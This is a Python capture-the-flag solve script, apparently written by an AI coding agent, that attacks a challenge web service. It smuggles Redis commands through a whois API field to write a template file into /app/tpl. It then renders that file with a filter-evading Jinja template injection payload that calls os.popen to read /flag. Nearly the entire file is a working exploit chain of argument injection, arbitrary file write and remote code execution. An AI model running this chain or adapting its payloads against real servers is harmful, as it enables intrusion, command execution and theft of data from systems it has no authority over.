#!/usr/bin/env python3
import os
import re
import sys
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path

BASE = os.environ.get("CHAL_BASE", "http://e8fe605d01e94475a3eb418ecd20d9420.chal2.teagod.tech:8003").rstrip("/")
OUT = Path(__file__).resolve().parent / "solve_request_attr"
OUT.mkdir(exist_ok=True)

NAME = "rceattr"
PAYLOAD = "n{{request.args.n}}x{{request|attr(request.args.a)|attr(request.args.b)|attr(request.args.c)|attr(request.args.d)(request.args.e)|attr(request.args.d)(request.args.i)(request.args.j)|attr(request.args.f)(request.args.g)|attr(request.args.h)()}}"
PARAMS = {
    "a": "__class__",
    "b": "__init__",
    "c": "__globals__",
    "d": "__getitem__",
    "e": "__builtins__",
    "f": "popen",
    "g": "/flag",
    "h": "read",
    "i": "__import__",
    "j": "os",
    "n": os.environ.get("VERIFY_NONCE", "codexnonce"),
}

assert "_" not in PAYLOAD and "/flag" not in PAYLOAD and "globals" not in PAYLOAD and "popen" not in PAYLOAD

def api(domain):
    req = urllib.request.Request(
        BASE + "/api/whois",
        data=urllib.parse.urlencode({"domain": domain}).encode(),
        headers={"Content-Type": "application/x-www-form-urlencoded", "User-Agent": "codex-solve-request-attr"},
        method="POST",
    )
    try:
        with urllib.request.urlopen(req, timeout=10) as r:
            return r.status, r.read().decode(errors="replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode(errors="replace")
    except Exception as e:
        return "EXC", repr(e)

def redis(cmd):
    return api(f"-h 127.0.0.1 -p 6379 {cmd}")

def render():
    q = {"tpl": NAME}
    q.update(PARAMS)
    url = BASE + "/render?" + urllib.parse.urlencode(q)
    try:
        with urllib.request.urlopen(url, timeout=12) as r:
            return r.status, r.read().decode(errors="replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode(errors="replace")
    except Exception as e:
        return "EXC", repr(e)

log = []
for cmd in [
    "FLUSHDB",
    "CONFIG SET dir /app/tpl",
    f"CONFIG SET dbfilename {NAME}.tpl",
    f"SET {NAME} {PAYLOAD}",
    "SAVE",
]:
    st, out = redis(cmd)
    log.append(f"{cmd} => {st} {out[:500]}")
    if st != 200:
        (OUT / "run.log").write_text("\n".join(log), errors="replace")
        print("\n".join(log))
        sys.exit(1)

st, body = render()
log.append(f"render => {st}\n{body[:4000]}")
(OUT / "run.log").write_text("\n".join(log), errors="replace")
(OUT / "render.body").write_text(body, errors="replace")
print("\n".join(log))

m = re.search(r"NHNC\{[^}\s]+\}", body)
if m:
    print("FLAG", m.group(0))
    sys.exit(0)
sys.exit(1)
